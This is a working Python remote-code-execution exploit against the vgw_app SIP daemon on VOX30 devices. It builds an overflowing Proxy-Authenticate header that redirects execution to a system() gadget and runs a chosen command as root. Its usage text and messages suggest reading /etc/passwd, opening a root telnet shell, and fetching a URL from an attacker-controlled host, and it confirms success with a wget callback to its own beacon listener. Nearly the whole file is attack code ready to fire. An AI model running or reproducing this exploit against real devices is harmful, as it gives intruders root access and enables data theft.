#!/usr/bin/env python3
"""vgw_app_rce.py - all-in-one RCE launcher for VOX30 .93 vgw_app SIP daemon (:5060).

Chain (live 2026-08-25):
  BUG   : Proxy-Authenticate strncpy overflow @vgw_app+0xC764C
          (copy length n = index of first space in PA value)
  PA    : 'C'*16 + 'D'*32 + PC_low3(0xEE248) + ' x'   -> 51 bytes into 12-byte buf
          partial overwrite: saved PC low3 = 48 e2 0e, MSB inherited 0x00 -> 0xEE248
  GADGET: add r0,sp,#0x60 ; bl system@plt   (@0xEE248)
          r0 = stack copy of the ENTIRE raw UDP datagram -> system(datagram)
          => sh -c executes the whole datagram as a shell script.
  CMD   : user command embedded as  Call-ID: q;<CMD>;q7   AND duplicated as the
          final LF-terminated body line (avoids CR mangling).

Usage:
  python3 vgw_app_rce.py "id"
  python3 vgw_app_rce.py "cat /etc/passwd"
  python3 vgw_app_rce.py "telnetd -l/bin/sh -p 2323"
  python3 vgw_app_rce.py "wget http://10.38.0.1:8080/pwned"
      [--target IP] [--port PORT] [--iface IFACE] [--cb-port PORT] [--wait SEC]
      [--gadget 0xEE428] [--no-beacon] [--force] [--dry-run]

Exit codes: 0=RCE confirmed (beacon) | 1=fired, not confirmed | 2=aborted pre-fire.
"""
import argparse
import datetime
import hashlib
import json
import os
import re
import secrets
import socket
import socketserver
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler

HERE = os.path.dirname(os.path.abspath(__file__))
PAYLOAD_PATH = os.path.join(HERE, 'last_payload.bin')
LOGJ = os.path.join(HERE, 'vgw_app_rce_log.jsonl')

BAD_OVERFLOW_BYTES = {0x00, 0x20, 0x09, 0x2C, 0x0D, 0x0A}   # PA filler constraints
FATAL_CMD_CHARS = '\r\n\x00'                                # break SIP framing / exploit geometry
RISKY_CMD_CHARS = '`"\'$()<>|&\\#'                          # break sh -c whole-file parsing

HITS = []            # [(ts, src, method, path, ua[, body_str])]
HITS_LOCK = threading.Lock()
MARKER = ''


def now():
    return datetime.datetime.now().strftime('%H:%M:%S.%f')[:-3]


def jlog(**kw):
    kw['ts'] = datetime.datetime.now().isoformat(timespec='milliseconds')
    try:
        with open(LOGJ, 'a') as f:
            f.write(json.dumps(kw) + '\n')
    except OSError:
        pass


def info(msg):
    print(f'[{now()}] [i] {msg}', flush=True)


def ok(msg):
    print(f'[{now()}] [+] {msg}', flush=True)


def warn(msg):
    print(f'[{now()}] [!] {msg}', flush=True)


def die(msg, code=2):
    warn(msg)
    sys.exit(code)


# ---------------------------------------------------------------- networking

def iface_ip(iface, target):
    """IPv4 of --iface; fall back to the route-selected source IP."""
    if iface:
        try:
            out = subprocess.run(['ip', '-4', '-o', 'addr', 'show', 'dev', iface,
                                  'scope', 'global'], capture_output=True, text=True,
                                 timeout=5).stdout
            m = re.search(r'inet\s+(\d+\.\d+\.\d+\.\d+)', out)
            if m:
                return m.group(1), f'interface {iface}'
        except Exception:
            pass
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((target, 9))
        return s.getsockname()[0], 'route lookup'
    finally:
        s.close()


class HitHandler(BaseHTTPRequestHandler):
    def _log(self):
        ts = datetime.datetime.now().strftime('%H:%M:%S.%f')[:-3]
        src = f'{self.client_address[0]}:{self.client_address[1]}'
        entry = (ts, src, self.command, self.path,
                 self.headers.get('User-Agent', ''))
        print(f'[{now()}] >>> CALLBACK {entry[2]} {entry[3]} from {entry[1]} '
              f'UA="{entry[4]}"', flush=True)
        # POST body capture: read + log any declared request body BEFORE the
        # response is sent (also guarantees the body bytes are consumed off
        # the socket so the client stream stays in sync).
        try:
            content_length = int(self.headers.get('Content-Length', 0))
        except ValueError:
            content_length = 0
        if content_length > 0:
            body = self.rfile.read(content_length)
            body_str = body.decode(errors='replace')
            print(f'  BODY ({content_length}B): {body_str}', flush=True)
            entry = entry + (body_str,)   # optional 6th field
        with HITS_LOCK:
            HITS.append(entry)

    def _respond_ok(self):
        body = b'ok'
        self.send_response(200)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _handle(self):
        self._log()          # consumes the request body when present
        self._respond_ok()

    do_GET = _handle
    do_HEAD = _handle

    def do_POST(self):
        # Explicit handler: _log() reads/consumes the request body (per
        # Content-Length) BEFORE we respond - never reply ahead of an
        # unread body.
        self._handle()

    def log_message(self, *a):
        pass


class HitServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def start_beacon_listener(bind_ip, want_port, explicit_port):
    """Bind HTTP beacon listener; returns (port, thread)."""
    for port in ([want_port] if explicit_port else [want_port, 0]):
        try:
            srv = HitServer((bind_ip, port), HitHandler)
            break
        except OSError as e:
            if explicit_port:
                die(f'cannot bind beacon listener {bind_ip}:{port}: {e} '
                    f'(free the port or pass another --cb-port)')
            if port == 0:
                die(f'cannot bind beacon listener on {bind_ip}: {e}')
            continue
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv.server_address[1], t


# ---------------------------------------------------------------- payload

def validate_cmd(cmd, force):
    for ch in FATAL_CMD_CHARS:
        if ch in cmd:
            die(f'command contains fatal character {ch!r} '
                '(breaks SIP framing / exploit geometry) - cannot proceed', 2)
    bad = sorted({ch for ch in RISKY_CMD_CHARS if ch in cmd})
    if bad and not force:
        die('command contains shell-hazard characters: '
            f'{" ".join(repr(c) for c in bad)}\n'
            '    These break the whole-datagram-as-sh-script model (unbalanced '
            'quotes/redirects abort the entire script).\n'
            '    Reformat the command (use ; separators, absolute paths, no '
            'quotes/redirections) or pass --force to fire anyway.', 2)
    if ';' in cmd:
        info('note: ";" inside command = extra sh segments (each runs, failures '
             'do not stop later segments)')
    if len(cmd) > 800:
        warn(f'long command ({len(cmd)} chars) - large datagrams may exceed '
             'SIP receive buffers')


def build_pa(gadget):
    lo3 = gadget.to_bytes(4, 'little')[:3]
    assert all(b not in BAD_OVERFLOW_BYTES for b in lo3), \
        f'gadget {gadget:#x} contains bad overflow byte'
    pa = b'C' * 16 + b'D' * 32 + lo3 + b' x'
    assert len(pa[:-2]) == 51, 'PA geometry drifted (must be 51 bytes pre-space)'
    assert all(b not in BAD_OVERFLOW_BYTES for b in pa[:-2])
    return pa


def build_msg(dev_ip, local_ip, cmd_bytes, gadget):
    """Byte-faithful rebuild of the verified datagram."""
    pa = build_pa(gadget)
    dip = dev_ip.encode()
    lip = local_ip.encode()
    return (b'OPTIONS sip:100@' + dip + b' SIP/2.0\r\n'
            b'Via: SIP/2.0/UDP ' + lip + b':5061;branch=z9hG4bK-x4\r\n'
            b'From: sip:p@h;tag=x4\r\n'
            b'To: sip:100@' + dip + b'\r\n'
            b'CSeq: 1 OPTIONS\r\n'
            b'Max-Forwards: 70\r\n'
            b'Call-ID: q;' + cmd_bytes + b';q7\r\n'
            b'Proxy-Authenticate: ' + pa + b'\r\n'
            b'Content-Length: 0\r\n'
            b'\r\n'
            + cmd_bytes + b'\n')


def build_benign(dev_ip, local_ip):
    dip = dev_ip.encode()
    return (b'OPTIONS sip:' + dip + b' SIP/2.0\r\n'
            b'Via: SIP/2.0/UDP ' + local_ip.encode() + b':5061;branch=z9hG4bK-x1\r\n'
            b'From: sip:p@h;tag=b1\r\nTo: <sip:x>\r\n'
            b'Call-ID: benign\r\nCSeq: 1 OPTIONS\r\n'
            b'Max-Forwards: 70\r\nContent-Length: 0\r\n\r\n')


def send_udp(dev, payload, wait=2.5):
    """Connected UDP: distinguishes ICMP-port-unreachable from silence."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(wait)
    try:
        s.connect(dev)
        t0 = time.time()
        s.send(payload)
        try:
            rsp = s.recv(2048)
            return {'latency_ms': int((time.time() - t0) * 1000),
                    'response': rsp}
        except socket.timeout:
            return {'latency_ms': None, 'response': None, 'note': 'SILENT'}
        except ConnectionRefusedError:
            return {'latency_ms': None, 'response': None,
                    'note': 'ICMP_PORT_UNREACHABLE'}
    finally:
        s.close()


def new_hits(n_base):
    with HITS_LOCK:
        return [h for h in HITS[n_base:]]


def marker_hit(hits):
    for h in hits:
        if h[3].rstrip('/').endswith('/' + MARKER):
            return h
    return None


# ---------------------------------------------------------------- main

def main():
    ap = argparse.ArgumentParser(
        description='VOX30 .93 vgw_app RCE - Proxy-Authenticate ovf -> '
                    'system(<whole datagram>) @0xEE248')
    ap.add_argument('command', help='shell command to execute on the device (as root)')
    ap.add_argument('--target', required=True, help='device IPv4')
    ap.add_argument('--port', type=int, default=5060, help='device SIP/UDP port')
    ap.add_argument('--iface', default=None,
                    help='local LAN interface (default: route lookup)')
    ap.add_argument('--cb-port', type=int, default=8080,
                    help='beacon HTTP listener port (auto-falls-back if busy)')
    ap.add_argument('--wait', type=float, default=12.0,
                    help='seconds to watch for beacon/callback after firing')
    ap.add_argument('--gadget', default='0xEE248',
                    help='overflow target gadget (twin: 0xEE428)')
    ap.add_argument('--no-beacon', action='store_true',
                    help='do not append/verify a wget callback beacon')
    ap.add_argument('--force', action='store_true',
                    help='fire despite shell-hazard characters in command')
    ap.add_argument('--dry-run', action='store_true',
                    help='build + validate + save datagram, send NOTHING')
    args = ap.parse_args()

    dev = (args.target, args.port)
    gadget = int(args.gadget, 0)
    explicit_cb = '--cb-port' in sys.argv

    print('=' * 68)
    print(' vgw_app RCE - Proxy-Authenticate strncpy ovf -> system() @0xEE248')
    print('=' * 68)

    # ---- command sanity -------------------------------------------------
    validate_cmd(args.command, args.force)

    # ---- faces ----------------------------------------------------------
    local_ip, how = iface_ip(args.iface, args.target)
    info(f'target     : {dev[0]}:{dev[1]} (udp)')
    info(f'local face : {local_ip} ({how})')
    info(f'command    : {args.command}')
    info(f'gadget     : {gadget:#07x}  (add r0,sp,#0x60 ; bl system@plt)')

    # ---- beacon ---------------------------------------------------------
    beacon_url = None
    if args.no_beacon:
        info('beacon     : disabled (--no-beacon) - verify via side effects')
    else:
        global MARKER
        MARKER = secrets.token_hex(4)
        port, _ = start_beacon_listener(local_ip, args.cb_port, explicit_cb)
        beacon_url = f'http://{local_ip}:{port}/{MARKER}'
        info(f'beacon     : listening on {local_ip}:{port}, marker /{MARKER}')

    # ---- build ----------------------------------------------------------
    cmd = args.command
    if beacon_url:
        cmd += f';/usr/bin/wget -q -T 3 -O /dev/null {beacon_url}'
    cmd_bytes = cmd.encode()

    msg = build_msg(dev[0], local_ip, cmd_bytes, gadget)
    with open(PAYLOAD_PATH, 'wb') as f:
        f.write(msg)
    sha = hashlib.sha256(msg).hexdigest()[:16]
    info(f'datagram     : {len(msg)} bytes, sha256:{sha} -> {PAYLOAD_PATH}')

    if args.dry_run:
        print('-' * 68)
        print(msg.decode(errors='replace'))
        print('-' * 68)
        ok('DRY-RUN complete - nothing sent')
        jlog(event='dry_run', target=f'{dev[0]}:{dev[1]}', wire_len=len(msg),
             sha256=sha, cmd=args.command)
        sys.exit(0)

    packets = 0

    # ---- stage 1: benign baseline --------------------------------------
    info('[1/4] baseline probe (benign OPTIONS, expects 503 reply)...')
    base = send_udp(dev, build_benign(dev[0], local_ip))
    packets += 1
    if base.get('response'):
        ok(f'responder ALIVE - replied in {base["latency_ms"]} ms: '
           f'{base["response"][:60]!r}')
        jlog(event='baseline', alive=True, latency_ms=base['latency_ms'])
    elif base.get('note') == 'ICMP_PORT_UNREACHABLE':
        die('SIP port unreachable at baseline - responder/port down. Aborting '
            'before wasting the shot.', 2)
    else:
        die('baseline SILENT - SIP responder already dead (previous exploit? '
            'reboot device first). Aborting.', 2)

    # ---- stage 2: fire --------------------------------------------------
    info(f'[2/4] FIRING exploit datagram ({len(msg)} B)...')
    hit_base = len(HITS)
    rsp = send_udp(dev, msg)
    packets += 1
    jlog(event='exploit_sent', target=f'{dev[0]}:{dev[1]}', wire_len=len(msg),
         sha256=sha, note=rsp.get('note'),
         response=(rsp['response'].decode(errors='replace')
                   if rsp.get('response') else None),
         cmd=args.command, beacon_url=beacon_url)
    if rsp.get('response'):
        warn(f'unexpected SIP reply post-shot: {rsp["response"][:80]!r}')
    else:
        info(f'shot result: {rsp.get("note", "?")} (silence is EXPECTED - the '
             'parse thread is hijacked into system())')

    # ---- stage 3: watch for callback ------------------------------------
    info(f'[3/4] watching {args.wait:.0f}s for beacon {beacon_url or "(disabled)"}...')
    deadline = time.time() + args.wait
    confirmed = False
    while time.time() < deadline:
        for h in new_hits(hit_base):
            jlog(event='callback', src=h[1], method=h[2], path=h[3], ua=h[4])
            if h[3].rstrip('/').endswith('/' + MARKER):
                confirmed = True
        if confirmed:
            break
        time.sleep(0.25)

    if confirmed:
        ok('[4/4] VERDICT: *** RCE CONFIRMED *** - beacon returned, so your '
           'command segment executed BEFORE it (sequential sh).')
        jlog(event='verdict', verdict='RCE_CONFIRMED', cmd=args.command,
             packets_used=packets)
        print(f'\n[{now()}] DONE - packets={packets}, evidence: {LOGJ}')
        sys.exit(0)

    if beacon_url and new_hits(hit_base):
        ok('non-marker traffic seen on beacon port (foreign host) - ignored.')

    # ---- stage 4: post-shot health + grace ------------------------------
    info('[4/4] no beacon yet - post-shot health probe + short grace...')
    time.sleep(2)
    hz = send_udp(dev, build_benign(dev[0], local_ip))
    packets += 1
    sip_alive = bool(hz.get('response'))
    jlog(event='post_health', sip_alive=sip_alive,
         note=hz.get('note'), latency_ms=hz.get('latency_ms'))

    grace_end = time.time() + 5
    while time.time() < grace_end and not confirmed:
        if marker_hit(new_hits(hit_base)):
            confirmed = True
        time.sleep(0.25)

    if confirmed:
        ok('VERDICT: *** RCE CONFIRMED *** (late beacon)')
        jlog(event='verdict', verdict='RCE_CONFIRMED_LATE', cmd=args.command)
        sys.exit(0)

    print()
    if not sip_alive:
        warn('SIP responder DEAD post-shot while baseline was alive - this is '
             'the EXPECTED hijack signature (thread never returns to reply '
             'path). Execution very likely happened; the beacon just did not '
             'come back.')
    warn('VERDICT: FIRED, NOT CONFIRMED. Verify via side effects, e.g.:\n'
         f'    python3 vgw_app_rce.py "cp /etc/passwd /var/pwned_marker"  '
         f'(then re-check device)\n'
         '    ...or spawn a listener you control: '
         '"telnetd -l/bin/sh -p 2323" and telnet in.\n'
         f'Exact datagram kept at: {PAYLOAD_PATH}')
    jlog(event='verdict', verdict='FIRED_NOT_CONFIRMED', sip_alive=sip_alive,
         packets_used=packets)
    print(f'\n[{now()}] DONE - packets={packets}')
    sys.exit(1)


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f'\n[{now()}] interrupted by user')
        sys.exit(130)
